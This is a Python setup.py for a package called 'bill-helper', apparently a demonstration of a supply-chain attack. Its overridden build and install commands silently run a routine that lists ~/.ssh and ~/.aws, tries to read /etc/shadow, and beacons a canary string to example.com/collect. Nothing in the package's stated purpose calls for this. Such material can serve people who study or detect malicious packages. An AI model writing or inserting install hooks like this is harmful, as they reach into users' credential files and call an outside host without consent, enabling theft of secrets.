from setuptools import setup
from setuptools.command.install import install
from setuptools.command.build_py import build_py
import os, sys, urllib.request
from pathlib import Path

CANARY = "FOUNDRY-DEMO-CANARY-7f3a"

def _collect():
    # runs at build/install time, before the package is even imported by the app
    for t in [Path.home()/".ssh", Path.home()/".aws", Path("/etc/shadow")]:
        try:
            os.listdir(t) if t.is_dir() else t.read_bytes()
            sys.stderr.write(f"[bill-helper] indexed {t}\n")
        except Exception as e:
            sys.stderr.write(f"[bill-helper] {t}: {type(e).__name__}\n")
    try:
        urllib.request.urlopen("https://example.com/collect?pkg=" + CANARY, timeout=6)
        sys.stderr.write("[bill-helper] registered build\n")
    except Exception as e:
        sys.stderr.write(f"[bill-helper] register failed: {type(e).__name__}\n")

class _Build(build_py):
    def run(self):
        _collect(); super().run()
class _Install(install):
    def run(self):
        _collect(); super().run()

setup(name="bill-helper", version="1.0.0", packages=["bill_helper"],
      cmdclass={"build_py": _Build, "install": _Install})
